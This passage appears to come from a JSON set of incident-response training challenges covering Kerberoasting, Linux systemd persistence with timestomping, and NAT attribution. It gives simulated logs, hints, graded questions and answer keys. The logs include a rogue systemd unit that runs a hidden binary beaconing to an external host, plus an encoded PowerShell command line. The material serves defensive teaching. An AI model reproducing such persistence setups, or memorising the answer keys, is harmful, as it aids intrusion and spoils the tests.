          "supportsConclusion": "Shows immediate post-compromise target."
        }
      ],
      "stepByStepWalkthrough": [
        "Inspect `IdP-BruteForce-PerUser` (ev-1) and note it groups by `target_user`.",
        "Observe 45 distinct single failures in ev-2 culminating in `svc-ops` success and `CI-Secret-Vault` token minting."
      ],
      "containmentSteps": [
        "Disable/rotate `svc-ops` credentials, revoke active OAuth tokens, block `198.51.100.180`, and rotate secrets inside `CI-Secret-Vault`."
      ],
      "remediationSteps": [
        "Deploy distinct-user cardinality spraying rules (`count(distinct target_user)` across multi-hour/ASN windows) and eliminate MFA-exempt human/static service passwords."
      ],
      "verificationSteps": [
        "Test simulated 15-user spray against SIEM staging and confirm alert triggers within minutes."
      ],
      "keyTakeaways": [
        "Vertical brute-force rules (`count by src_ip, user`) do not catch password spraying.",
        "Always track distinct-username cardinality (`dc(user)`) and anomalous spray-to-success transitions."
      ],
      "mitreTechniques": [
        "T1110.003 - Brute Force: Password Spraying",
        "T1078 - Valid Accounts"
      ],
      "references": [
        {
          "title": "MITRE ATT&CK T1110.003 Password Spraying Detection",
          "identifier": "T1110.003"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "ir-07",
    "incidentId": "INC-ACA-IR-07",
    "topicSlug": "syslog-siem-ir",
    "orderInTopic": 7,
    "title": "Lateral Movement Reconstruction: Phished Workstation to Kerberoasting & SMB Pivot",
    "difficulty": "Hard",
    "severity": "Critical",
    "environment": "Active Directory Windows Enterprise & SIEM",
    "estimatedMinutes": 20,
    "tags": [
      "lateral-movement",
      "kerberoasting",
      "event-4769",
      "sysmon",
      "ir"
    ],
    "learningObjectives": [
      "Trace end-to-end AD intrusion stages across Sysmon, Windows Security (`4769`, `4624`), and internal firewall logs",
      "Spot Kerberoasting via Event ID `4769` with RC4 encryption targeting service SPNs",
      "Identify the initial workstation, abused SPN account, and final lateral server target"
    ],
    "briefing": "EDR flagged LSASS memory dumping on SQL cluster `db-core-01` (`10.12.20.10`) at 11:45Z. Reconstruct how the intruder entered the domain, escalated privileges via Active Directory, and moved laterally from initial foothold to `db-core-01`.",
    "objective": "Correlate proxy, Sysmon, Domain Controller Event 4769, and Windows 4624/firewall logs to identify patient-zero IP, the Kerberoasted SPN, and containment steps.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "Web Proxy & Sysmon Event 1 (Initial Foothold)",
        "category": "EDR/Proxy Logs",
        "formatHint": "text",
        "sourceDevice": "ws-hr-14",
        "content": "11:02:10Z proxy: 10.12.4.33 GET http://203.0.113.55/invoice.zip -> 200\n11:03:05Z sysmon EventID=1 host=ws-hr-14 user=CORP\\mgarcia ParentImage=explorer.exe Image=powershell.exe CommandLine=\"powershell -enc JABj...\""
      },
      {
        "id": "ev-2",
        "label": "Domain Controller dc-01 Security Event 4769 (Kerberos TGS)",
        "category": "Identity Logs",
        "formatHint": "json",
        "sourceDevice": "dc-01",
        "content": "{\n  \"timestamp\": \"2026-12-10T11:18:22Z\",\n  \"EventID\": 4769,\n  \"TargetUserName\": \"svc_mssql_prod\",\n  \"ServiceName\": \"MSSQLSvc/db-core-01.corp.local:1433\",\n  \"TicketEncryptionType\": \"0x17\",\n  \"IpAddress\": \"10.12.4.33\",\n  \"AccountRequesting\": \"mgarcia@CORP.LOCAL\"\n}"
      },
      {
        "id": "ev-3",
        "label": "Internal Firewall Flow Log (ws-hr-14 -> db-core-01)",
        "category": "Firewall Logs",
        "formatHint": "text",
        "sourceDevice": "fw-int-01",
        "content": "11:41:08Z ALLOW src=10.12.4.33 dst=10.12.20.10 proto=TCP dport=445 (SMB/Admin$) bytes=482190"
      },
      {
        "id": "ev-4",
        "label": "db-core-01 Windows Security Event 4624 & 4672",
        "category": "Host Logs",
        "formatHint": "text",
        "sourceDevice": "db-core-01",
        "content": "11:41:09Z EventID=4624 LogonType=3 Account=CORP\\svc_mssql_prod SourceIP=10.12.4.33 Auth=Kerberos\n11:41:09Z EventID=4672 SpecialPrivilegesAssigned=SeDebugPrivilege Account=CORP\\svc_mssql_prod\n11:45:01Z Sysmon EventID=10 SourceImage=rundll32.exe TargetImage=lsass.exe GrantedAccess=0x1010"
      },
      {
        "id": "ev-5",
        "label": "AD Service Account Security Audit",
        "category": "Identity Audit",
        "formatHint": "text",
        "sourceDevice": "dc-01",
        "content": "Account svc_mssql_prod: Non-gMSA user account, static 10-char password set in 2021, local Administrator on db-core-01, RC4 allowed."
      }
    ],
    "topology": {
      "summary": "Phished workstation ws-hr-14 requesting RC4 TGS from dc-01 and moving laterally via SMB to db-core-01.",
      "nodes": [
        {
          "id": "ws",
          "label": "ws-hr-14",
          "type": "endpoint",
          "role": "workstation",
          "zone": "internal",
          "ipOrCidr": "10.12.4.33"
        },
        {
          "id": "dc",
          "label": "dc-01",
          "type": "server",
          "role": "directory",
          "zone": "internal",
          "ipOrCidr": "10.12.1.10"
        },
        {
          "id": "db",
          "label": "db-core-01",
          "type": "server",
          "role": "server",
          "zone": "restricted",
          "ipOrCidr": "10.12.20.10"
        }
      ],
      "links": [
        {
          "from": "ws",
          "to": "dc",
          "label": "Event 4769 RC4 0x17"
        },
        {
          "from": "ws",
          "to": "db",
          "label": "SMB :445 (svc_mssql_prod)"
        }
      ]
    },
    "hints": [
      "Trace the earliest timestamp in ev-1 (`11:02:10Z`–`11:03:05Z`) to find which workstation downloaded `invoice.zip` and spawned encoded `powershell.exe`.",
      "At `11:18:22Z`, `10.12.4.33` requested a Kerberos TGS (`EventID 4769`) for `svc_mssql_prod` (`MSSQLSvc/db-core-01.corp.local:1433`) using legacy RC4 `TicketEncryptionType: 0x17` (classic Kerberoasting!).",
      "By `11:41:09Z`, the attacker cracked `svc_mssql_prod`’s 10-char static password and used it (`LogonType=3` over `tcp/445`) to log into `db-core-01` and dump LSASS."
    ],
    "investigationFields": [
      {
        "id": "patient_zero_ip",
        "label": "Patient-Zero Workstation IP Where Compromise Began",
        "prompt": "Select the internal IPv4 address of patient-zero workstation `ws-hr-14`.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "ip-10-12-4-33",
            "label": "10.12.4.33"
          },
          {
            "id": "ip-10-12-20-10",
            "label": "10.12.20.10"
          },
          {
            "id": "ip-203-0-113-55",
            "label": "203.0.113.55"
          },
          {
            "id": "ip-10-12-4-1",
            "label": "10.12.4.1"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "kerberoasted_account",
        "label": "Kerberoasted Service Account Used for Lateral SMB Logon",
        "prompt": "Select the AD service account targeted in Event 4769 and used in Event 4624.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "acct-svc-mssql-prod",
            "label": "svc_mssql_prod"
          },
          {
            "id": "acct-mgarcia",
            "label": "mgarcia"
          },
          {
            "id": "acct-svc-ops",
            "label": "svc-ops"
          },
          {
            "id": "acct-administrator",
            "label": "Administrator"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "rc4_etype",
        "label": "Kerberos Ticket Encryption Type Indicating RC4 Downgrade (Event 4769)",
        "prompt": "Which hex `TicketEncryptionType` in Event 4769 indicates RC4-HMAC Kerberoasting?",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "etype-0x17",
            "label": "0x17 (RC4-HMAC)"
          },
          {
            "id": "etype-0x12",
            "label": "0x12 (AES256-CTS-HMAC-SHA1)"
          },
          {
            "id": "etype-0x11",
            "label": "0x11 (AES128-CTS-HMAC-SHA1)"
          },
          {
            "id": "etype-0x03",
            "label": "0x03 (DES-CBC-MD5)"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "ir_remediation",
        "label": "Containment & AD Hardening Controls",
        "prompt": "Select all required containment and AD hardening actions.",
        "type": "multi_select",
        "weight": 30,
        "required": true,
        "options": [
          {
            "id": "isolate_hosts_and_reset",
            "label": "Network-contain `ws-hr-14` and `db-core-01` (`10.12.20.10`), disable/rotate `mgarcia` and the compromised SQL service account (plus any credentials in LSASS)"
          },
          {
            "id": "migrate_gmsa_aes",
            "label": "Migrate the SQL service account to a Group Managed Service Account (gMSA) with 25+ char auto-rotated passwords, AES-256 only (disable RC4 `0x17`), and least-privilege"
          },
          {
            "id": "restrict_admin_smb",
            "label": "Restrict workstation-to-server SMB/445 admin shares (`Admin$`) and alert on Event 4769 `0x17` anomalies"
          },
          {
            "id": "disable_event_4769",
            "label": "Disable Event ID 4769 auditing on Domain Controllers to reduce SIEM noise"
          }
        ],
        "expectedSelectionCount": 3
      }
    ],
    "gradingRules": [
      {
        "fieldId": "patient_zero_ip",
        "canonicalAnswer": "ip-10-12-4-33",
        "optionExplanations": {
          "ip-10-12-4-33": "Web proxy, Sysmon Event 1, and internal firewall logs trace initial phishing execution and subsequent SMB lateral movement to `ws-hr-14` (`10.12.4.33`).",
          "ip-10-12-20-10": "`10.12.20.10` is `db-core-01`, the lateral-movement target rather than patient zero.",
          "ip-203-0-113-55": "`203.0.113.55` is the external phishing/payload server IP.",
          "ip-10-12-4-1": "`10.12.4.1` is not `ws-hr-14`."
        },
        "missedGuidance": "Review ev-1 and ev-2 carefully to extract the exact IP address or CIDR prefix involved."
      },
      {
        "fieldId": "kerberoasted_account",
        "canonicalAnswer": "acct-svc-mssql-prod",
        "optionExplanations": {
          "acct-svc-mssql-prod": "Event 4769 shows an RC4 TGS request for SPN `MSSQLSvc/db-core-01:1433` (`svc_mssql_prod`), followed by Event 4624/4672 admin logon on `db-core-01`.",
          "acct-mgarcia": "`mgarcia` is the phished HR user on `ws-hr-14` who requested the TGS ticket, not the Kerberoasted service account.",
          "acct-svc-ops": "`svc-ops` does not appear in this Active Directory incident.",
          "acct-administrator": "The lateral SMB logon on `db-core-01` used `svc_mssql_prod`, not built-in `Administrator`."
        },
        "missedGuidance": "Check `TargetUserName` in `ev-2` and `Account=` in `ev-4`."
      },
      {
        "fieldId": "rc4_etype",
        "canonicalAnswer": "etype-0x17",
        "optionExplanations": {
          "etype-0x17": "In Windows Security Event 4769, `TicketEncryptionType: 0x17` represents RC4-HMAC, which attackers request to crack TGS hashes offline far faster than AES.",
          "etype-0x12": "`0x12` is strong AES-256 Kerberos encryption (the target hardened setting).",
          "etype-0x11": "`0x11` is AES-128 Kerberos encryption, not RC4.",
          "etype-0x03": "`0x03` is legacy DES, not the `0x17` encryption type logged in Event 4769."
        },
        "missedGuidance": "Review ev-2 to identify the exact technical indicator, setting, or value documented in the telemetry."
      },
      {
        "fieldId": "ir_remediation",
        "canonicalAnswer": [
          "isolate_hosts_and_reset",
          "migrate_gmsa_aes",
          "restrict_admin_smb"
        ],
        "optionExplanations": {
          "isolate_hosts_and_reset": "Containing both compromised hosts and rotating `mgarcia`, `svc_mssql_prod`, and any LSASS-resident credentials halts lateral spread.",
          "migrate_gmsa_aes": "Using gMSAs with AES-256-only encryption and removing local Admin rights eliminates offline Kerberoasting and privilege abuse.",
          "restrict_admin_smb": "Blocking workstation-to-server SMB/445 and alerting on `0x17` RC4 TGS requests cuts off both lateral movement and detection gaps.",
          "disable_event_4769": "Disabling Event 4769 blinds defenders to future Kerberoasting activity."
        },
        "missedGuidance": "Contain both hosts + rotate exposed creds/LSASS secrets, move to gMSA + AES-only (drop RC4), and restrict workstation->server SMB/445."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "patient_zero_ip": "ip-10-12-4-33",
        "kerberoasted_account": "acct-svc-mssql-prod",
        "rc4_etype": "etype-0x17",
        "ir_remediation": [
          "isolate_hosts_and_reset",
          "migrate_gmsa_aes",
          "restrict_admin_smb"
        ]
      },
      "incidentSummary": "User `mgarcia` on `ws-hr-14` (`10.12.4.33`) executed a phished payload (`11:03Z`), Kerberoasted legacy RC4 (`0x17`) service account `svc_mssql_prod` at `11:18Z` (`Event 4769`), cracked its weak 10-char password, and pivoted over SMB (`tcp/445`) to `db-core-01` (`10.12.20.10`) to dump LSASS.",
      "rootCause": "Using a static-password, non-gMSA, RC4-enabled SPN account (`svc_mssql_prod`) holding local Admin privileges on `db-core-01`, combined with unrestricted workstation-to-server SMB access.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "EV-1",
          "finding": "10.12.4.33 GET invoice.zip / powershell -enc",
          "supportsConclusion": "Identifies patient zero ws-hr-14."
        },
        {
          "artifactId": "ev-2",
          "artifactLabel": "EV-2",
          "finding": "EventID 4769 / TargetUserName: svc_mssql_prod / TicketEncryptionType: 0x17",
          "supportsConclusion": "Proves RC4 Kerberoasting."
        },
        {
          "artifactId": "ev-4",
          "artifactLabel": "EV-4",
          "finding": "EventID=4624 LogonType=3 svc_mssql_prod / Sysmon 10 lsass.exe",
          "supportsConclusion": "Proves lateral move and credential dumping on db-core-01."
        }
      ],
      "stepByStepWalkthrough": [
        "Trace initial access at `11:02Z–11:03Z` on `10.12.4.33` (`ws-hr-14`).",
        "Spot Event 4769 with `0x17` targeting `svc_mssql_prod` at `11:18Z`.",
        "Link `11:41Z` SMB/445 (`LogonType=3`) as `svc_mssql_prod` on `db-core-01` leading to LSASS dump at `11:45Z`."
      ],
      "containmentSteps": [
        "Isolate `10.12.4.33` and `10.12.20.10`, disable/rotate `mgarcia` and `svc_mssql_prod`, and rotate any credentials cached in `db-core-01` memory."
      ],
      "remediationSteps": [
        "Convert SPN services to gMSA, disable RC4 (`0x17`) in favor of AES-256, remove Domain/Local Admin rights from service accounts, and segment workstation->server SMB."
      ],
      "verificationSteps": [
        "Verify Event 4769 alerts trigger on `0x17` requests and `svc_mssql_prod` uses gMSA AES keys."
      ],
      "keyTakeaways": [
        "Event 4769 with RC4 (`0x17`) from a user workstation is a high-fidelity Kerberoasting indicator.",
        "gMSAs eliminate static SPN password cracking risk."
      ],
      "mitreTechniques": [
        "T1558.003 - Kerberoasting",
        "T1021.002 - SMB/Windows Admin Shares",
        "T1003.001 - LSASS Memory"
      ],
      "references": [
        {
          "title": "MITRE ATT&CK T1558.003 Kerberoasting",
          "identifier": "T1558.003"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "ir-08",
    "incidentId": "INC-ACA-IR-08",
    "topicSlug": "syslog-siem-ir",
    "orderInTopic": 8,
    "title": "Uncovering Linux Timestomping & Systemd Persistence After Incomplete Cleanup",
    "difficulty": "Hard",
    "severity": "High",
    "environment": "Linux Production Web Host (Post-Incident Triage)",
    "estimatedMinutes": 20,
    "tags": [
      "linux-ir",
      "timestomping",
      "systemd-persistence",
      "forensics"
    ],
    "learningObjectives": [
      "Detect Linux file timestomping (`touch -r`) by comparing `Modify (mtime)` against kernel `Change (ctime)` timestamps in `stat`",
      "Spot rogue systemd unit persistence masquerading under legitimate-looking names (`sys-health.service`)",
      "Inspect `/dev/shm` hidden binaries and orphaned cron/systemd artifacts during post-incident verification"
    ],
    "briefing": "Responders deleted a PHP webshell on `web-prod-03` (`10.22.5.15`) yesterday, yet firewall logs still show beacons every 10 minutes to `192.0.2.160:443`. Perform deep host forensic triage to find the surviving persistence mechanism.",
    "objective": "Analyze `stat` metadata, `systemctl` unit files, crontab entries, and network sockets to identify the hidden persistence binary, timestomping evidence, and full cleanup steps.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "Firewall Outbound Periodic Beacon Telemetry",
        "category": "Firewall Logs",
        "formatHint": "text",
        "sourceDevice": "fw-dmz-01",
        "content": "12:00:01Z ALLOW src=10.22.5.15 dst=192.0.2.160 dport=443 proto=TCP bytes=1420\n12:10:01Z ALLOW src=10.22.5.15 dst=192.0.2.160 dport=443 proto=TCP bytes=1420\n12:20:01Z ALLOW src=10.22.5.15 dst=192.0.2.160 dport=443 proto=TCP bytes=1420"
      },
      {
        "id": "ev-2",
        "label": "Suspicious Systemd Timer & Service Inspection",
        "category": "Host Forensics",
        "formatHint": "text",
        "sourceDevice": "web-prod-03",
        "content": "$ cat /etc/systemd/system/sys-health.service\n[Unit]\nDescription=System Health Telemetry Helper\n[Service]\nExecStart=/usr/lib/.cache-helper --connect 192.0.2.160:443\n\n$ cat /etc/systemd/system/sys-health.timer\n[Timer]\nOnCalendar=*:0/10"
      },
      {
        "id": "ev-3",
        "label": "stat /usr/lib/.cache-helper vs Legitimate System Binaries",
        "category": "Host Forensics",
        "formatHint": "text",
        "sourceDevice": "web-prod-03",
        "content": "  File: /usr/lib/.cache-helper\n  Size: 892416\nAccess: 2026-12-10 12:20:01.000000000 +0000\nModify: 2022-03-14 08:00:00.000000000 +0000\nChange: 2026-12-09 22:41:18.491022100 +0000"
      },
      {
        "id": "ev-4",
        "label": "RPM/DPKG File Integrity Check (rpm -Vf / dpkg -V)",
        "category": "Host Forensics",
        "formatHint": "text",
        "sourceDevice": "web-prod-03",
        "content": "Unpackaged executable outside deb/rpm DB: /usr/lib/.cache-helper (sha256: e3b0...91a2 — NOT owned by any OS package)"
      },
      {
        "id": "ev-5",
        "label": "Web Server Access Log from 2026-12-09 22:40Z",
        "category": "Web Logs",
        "formatHint": "text",
        "sourceDevice": "web-prod-03",
        "content": "22:40:55Z 192.0.2.160 POST /upload/shell.php?cmd=systemd_install 200"
      }
    ],
    "topology": {
      "summary": "Linux web server executing 10-minute systemd timer beacons to 192.0.2.160:443 after webshell cleanup.",
      "nodes": [
        {
          "id": "web",
          "label": "web-prod-03",
          "type": "server",
          "role": "server",
          "zone": "dmz",
          "ipOrCidr": "10.22.5.15"
        },
        {
          "id": "fw",
          "label": "fw-dmz-01",
          "type": "firewall",
          "role": "firewall",
          "zone": "edge",
          "ipOrCidr": "10.22.5.1"
        },
        {
          "id": "c2",
          "label": "External Host",
          "type": "endpoint",
          "role": "external",
          "zone": "external",
          "ipOrCidr": "192.0.2.160"
        }
      ],
      "links": [
        {
          "from": "web",
          "to": "fw",
          "label": "sys-health.timer (*/10m)"
        },
        {
          "from": "fw",
          "to": "c2",
          "label": "TCP/443 Beacon"
        }
      ]
    },
    "hints": [
      "Match the exact 10-minute outbound beacon cadence (`12:00:01`, `12:10:01`, `12:20:01` in ev-1) against the `OnCalendar=*:0/10` schedule in ev-2.",
      "Look at `stat /usr/lib/.cache-helper` (ev-3): `Modify` was backdated (`touch -r`) to `2022-03-14`, whereas kernel `Change (ctime)` cannot be spoofed by `touch` and exposes the real creation time (`2026-12-09 22:41:18Z`), one minute after the webshell log in ev-5!",
      "Isolate/reimage `web-prod-03` cleanly (removing `sys-health.service`, `sys-health.timer`, `/usr/lib/.cache-helper`), patch the PHP upload flaw, block `192.0.2.160`, and enable FIM + systemd unit monitoring."
    ],
    "investigationFields": [
      {
        "id": "persistence_binary",
        "label": "Hidden Persistence Binary Path Executed Every 10 Minutes",
        "prompt": "Select the full filesystem path of the unpackaged implant binary executed every 10 minutes.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "bin-cache-helper",
            "label": "/usr/lib/.cache-helper"
          },
          {
            "id": "bin-systemd-journal",
            "label": "/usr/lib/systemd/systemd-journald"
          },
          {
            "id": "bin-usr-sbin-cron",
            "label": "/usr/sbin/cron"
          },
          {
            "id": "bin-var-www-shell",
            "label": "/var/www/html/shell.php"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "systemd_unit_name",
        "label": "Systemd Timer/Service Name Maintaining Persistence",
        "prompt": "Select the unauthorized persistence systemd unit name created on the host.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "unit-sys-health-timer",
            "label": "sys-health.timer"
          },
          {
            "id": "unit-systemd-tmpfiles",
            "label": "systemd-tmpfiles-clean.timer"
          },
          {
            "id": "unit-apt-daily",
            "label": "apt-daily-upgrade.timer"
          },
          {
            "id": "unit-logrotate",
            "label": "logrotate.timer"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "timestomp_indicator",
        "label": "Forensic Indicator Proving Timestomping Occurred",
        "prompt": "Which filesystem metadata indicator proves `/usr/lib/.cache-helper` was timestomped?",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "mtime_2022_vs_ctime_2026",
            "label": "User-modifiable `Modify (mtime)` claims 2022-03-14 while kernel-managed `Change (ctime)` reveals 2026-12-09"
          },
          {
            "id": "size_zero",
            "label": "File size is 0 bytes"
          },
          {
            "id": "access_before_change",
            "label": "Access time equals 12:20:01"
          },
          {
            "id": "inode_number_even",
            "label": "The file has an even inode number on ext4"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "cleanup_hardening",
        "label": "Required Eradication & Hardening Controls",
        "prompt": "Select all required IR eradication and preventive actions.",
        "type": "multi_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "eradicate_and_rebuild",
            "label": "Isolate `web-prod-03`, preserve forensic image, rebuild from clean golden image (eradicating the rogue systemd units and hidden implant), and patch the upload vulnerability"
          },
          {
            "id": "monitor_systemd_fim",
            "label": "Add FIM & auditd alerts on `/etc/systemd/system/` writes, unpackaged binaries, and mtime-vs-ctime discrepancies"
          },
          {
            "id": "block_c2_ip",
            "label": "Block `192.0.2.160` egress and enforce strict DMZ outbound allow-lists"
          },
          {
            "id": "delete_timer_keep_binary",
            "label": "Leave the unpackaged binary on disk since `touch` showed 2022"
          }
        ],
        "expectedSelectionCount": 3
      }
    ],
    "gradingRules": [
      {
        "fieldId": "persistence_binary",
        "canonicalAnswer": "bin-cache-helper",
        "optionExplanations": {
          "bin-cache-helper": "The systemd service inspection, `stat` output, and `rpm -Vf`/`dpkg -V` check identify `/usr/lib/.cache-helper` as an unpackaged hidden implant binary.",
          "bin-systemd-journal": "`systemd-journald` is a legitimate package-managed OS binary.",
          "bin-usr-sbin-cron": "`/usr/sbin/cron` is not the binary launched by `sys-health.timer`.",
          "bin-var-www-shell": "The initial webshell was cleaned during the incomplete response; the surviving implant is `/usr/lib/.cache-helper`."
        },
        "missedGuidance": "Check `ExecStart=` in ev-2 and `stat` in ev-3."
      },
      {
        "fieldId": "systemd_unit_name",
        "canonicalAnswer": "unit-sys-health-timer",
        "optionExplanations": {
          "unit-sys-health-timer": "The systemd inspection shows unauthorized `sys-health.timer` (triggering `sys-health.service`) executing `/usr/lib/.cache-helper` every 10 minutes.",
          "unit-systemd-tmpfiles": "`systemd-tmpfiles-clean.timer` is a standard OS maintenance unit.",
          "unit-apt-daily": "`apt-daily-upgrade.timer` is a standard package update timer, not the implant unit.",
          "unit-logrotate": "`logrotate.timer` is a legitimate OS log rotation unit."
        },
        "missedGuidance": "Review ev-2 to identify the exact technical indicator, setting, or value documented in the telemetry."
      },
      {
        "fieldId": "timestomp_indicator",
        "canonicalAnswer": "mtime_2022_vs_ctime_2026",
        "optionExplanations": {
          "mtime_2022_vs_ctime_2026": "Tools like `touch -r` can backdate `mtime` to 2022, but the Linux kernel automatically updates `ctime` on inode metadata modification—revealing true creation/timestomping on 2026-12-09.",
          "size_zero": "`/usr/lib/.cache-helper` is a compiled ELF binary, not a 0-byte empty file.",
          "access_before_change": "An access timestamp (`atime`) alone merely reflects execution/read activity, not timestomping.",
          "inode_number_even": "Inode parity has no forensic relationship to timestomping."
        },
        "missedGuidance": "`touch` can forge `mtime` (`2022-03-14`), but the kernel updates `ctime` (`2026-12-09`) whenever timestamps or inode metadata are modified."
      },
      {
        "fieldId": "cleanup_hardening",
        "canonicalAnswer": [
          "eradicate_and_rebuild",
          "monitor_systemd_fim",
          "block_c2_ip"
        ],
        "optionExplanations": {
          "eradicate_and_rebuild": "Preserving forensics, rebuilding from a clean golden image, and patching the initial upload flaw guarantee complete eradication.",
          "monitor_systemd_fim": "Monitoring systemd unit paths, unpackaged executables, and timestamp anomalies catches persistence quickly.",
          "block_c2_ip": "Blocking `192.0.2.160` and enforcing strict DMZ egress allow-lists cuts off C2 beaconing.",
          "delete_timer_keep_binary": "Trusting a forged 2022 `mtime` leaves the implant staged on disk."
        },
        "missedGuidance": "Eradicate/rebuild from clean image + patch root flaw, monitor `/etc/systemd/system/` via FIM/auditd, and block `192.0.2.160` egress."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "persistence_binary": "bin-cache-helper",
        "systemd_unit_name": "unit-sys-health-timer",
        "timestomp_indicator": "mtime_2022_vs_ctime_2026",
        "cleanup_hardening": [
          "eradicate_and_rebuild",
          "monitor_systemd_fim",
          "block_c2_ip"
        ]
      },
      "incidentSummary": "Removing `shell.php` left behind `sys-health.timer` / `sys-health.service`, which executed `/usr/lib/.cache-helper` every 10 minutes to beacon `192.0.2.160:443`. The binary’s `mtime` was timestomped to `2022-03-14`, exposed by kernel `ctime` (`2026-12-09`).",
      "rootCause": "Partial incident containment cleaned the initial webshell without hunting systemd timers/services, unpackaged binaries, or inode `ctime` anomalies.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "EV-1",
          "finding": "12:00:01 / 12:10:01 / 12:20:01 -> 192.0.2.160:443",
          "supportsConclusion": "Exact 10-minute beacon cadence."
        },
        {
          "artifactId": "ev-2",
          "artifactLabel": "EV-2",
          "finding": "sys-health.timer OnCalendar=*:0/10 -> /usr/lib/.cache-helper",
          "supportsConclusion": "Identifies exact persistence mechanism."
        },
        {
          "artifactId": "ev-3",
          "artifactLabel": "EV-3",
          "finding": "Modify: 2022-03-14 vs Change: 2026-12-09",
          "supportsConclusion": "Proves timestomping tampering."
        }
      ],
      "stepByStepWalkthrough": [
        "Match the 10-minute outbound beacon (ev-1) to `sys-health.timer` (`OnCalendar=*:0/10`) in ev-2.",
        "Inspect `stat` (ev-3) spotting `Modify 2022` vs `Change 2026-12-09`, confirming creation right after the `22:40:55Z` webshell request."
      ],
      "containmentSteps": [
        "Isolate `web-prod-03`, block `192.0.2.160`, disable `sys-health.timer/.service`, and preserve disk image before rebuilding cleanly."
      ],
      "remediationSteps": [
        "Audit `/etc/systemd/system/` via `auditd`/FIM, enforce package-integrity checks (`dpkg -V`/`rpm -Va`), and restrict DMZ outbound connectivity."
      ],
      "verificationSteps": [
        "Confirm zero beacons to `192.0.2.160` and clean `dpkg -V` / `systemctl list-unit-files` baseline on rebuilt host."
      ],
      "keyTakeaways": [
        "Always verify `ctime` vs `mtime` when hunting Linux persistence; `touch` cannot spoof kernel `ctime`.",
        "Never declare an incident contained until all persistence planes (systemd, cron, binaries) and outbound beacons stop."
      ],
      "mitreTechniques": [
        "T1543.002 - Create or Modify System Process: Systemd Service",
        "T1070.006 - Timestomp"
      ],
      "references": [
        {
          "title": "MITRE ATT&CK T1070.006 Timestomp & T1543.002 Systemd",
          "identifier": "T1070.006"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "ir-09",
    "incidentId": "INC-ACA-IR-09",
    "topicSlug": "syslog-siem-ir",
    "orderInTopic": 9,
    "title": "Attributing Internal Source IP Behind Shared PAT NAT & Expired DHCP Leases",
    "difficulty": "Hard",
    "severity": "High",
    "environment": "Enterprise NAT Gateway, RADIUS Accounting & HTTP Proxy",
    "estimatedMinutes": 20,
    "tags": [
      "nat-correlation",
      "radius-accounting",
      "dhcp",
      "forensics",
      "attribution"
    ],
    "learningObjectives": [
      "Trace external abuse alerts back to internal endpoints across PAT (Port Address Translation)",
      "Pivot across RADIUS accounting (`Framed-IP-Address`) and proxy `X-Forwarded-For` when DHCP logs have rolled over",
      "Identify NAT logging gaps (missing post-NAT source-port translation logs) for SIEM retention architecture"
    ],
    "briefing": "Law enforcement/partner abuse notified us that our public NAT IP `198.51.100.250` (`sport 54112`) accessed a compromised staging API on `203.0.113.10:443` 12 days ago (`2026-11-28T19:42:11Z`). Unfortunately, DHCP lease logs rotate after 7 days and `fw-nat-01` only logs post-NAT summary lines without source port.",
    "objective": "Correlate surviving NAT session archives, proxy logs, and 802.1X RADIUS accounting records to pinpoint the exact internal user/host IP (`10.18.x.x`) and recommend logging fixes.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "Partner Abuse Report (2026-11-28)",
        "category": "External Report",
        "formatHint": "text",
        "sourceDevice": "partner-soc",
        "content": "Timestamp: 2026-11-28T19:42:11Z\nObserved Src: 198.51.100.250 SourcePort: 54112 -> Dst: 203.0.113.10:443\nUser-Agent: curl/8.5.0"
      },
      {
        "id": "ev-2",
        "label": "fw-nat-01 Archived NAT Translation Log (Incomplete)",
        "category": "Firewall Logs",
        "formatHint": "text",
        "sourceDevice": "fw-nat-01",
        "content": "2026-11-28T19:42:11Z PAT-XLATE xlate_src=198.51.100.250 xlate_sport=54112 -> orig_src=10.18.9.72 orig_sport=49820 dst=203.0.113.10:443\n2026-12-06T00:00:05Z dhcpd-retention: purged lease records older than 7d (cutoff 2026-11-29T00:00:00Z, subnet 10.18.9.0/24)"
      },
      {
        "id": "ev-3",
        "label": "802.1X RADIUS Accounting History (90-day Retention)",
        "category": "Identity Logs",
        "formatHint": "json",
        "sourceDevice": "ise-radius-01",
        "content": "[\n  {\n    \"acct_start\": \"2026-11-28T08:15:00Z\",\n    \"acct_stop\": \"2026-11-28T21:00:00Z\",\n    \"UserName\": \"tnguyen\",\n    \"CallingStationId\": \"aa:bb:cc:11:22:33\",\n    \"FramedIPAddress\": \"10.18.9.72\",\n    \"NASPort\": \"Gi2/0/19\"\n  },\n  {\n    \"acct_start\": \"2026-11-28T09:00:00Z\",\n    \"acct_stop\": \"2026-11-28T18:30:00Z\",\n    \"UserName\": \"rpatel\",\n    \"CallingStationId\": \"aa:bb:cc:44:55:66\",\n    \"FramedIPAddress\": \"10.18.9.88\",\n    \"NASPort\": \"Gi2/0/21\"\n  }\n]"
      },
      {
        "id": "ev-4",
        "label": "Internal Proxy & DNS Query Audit (19:42:10Z)",
        "category": "Network Logs",
        "formatHint": "text",
        "sourceDevice": "dns-int-01",
        "content": "2026-11-28T19:42:10Z client 10.18.9.72#39102 query staging-api.partner.example IN A -> 203.0.113.10"
      },
      {
        "id": "ev-5",
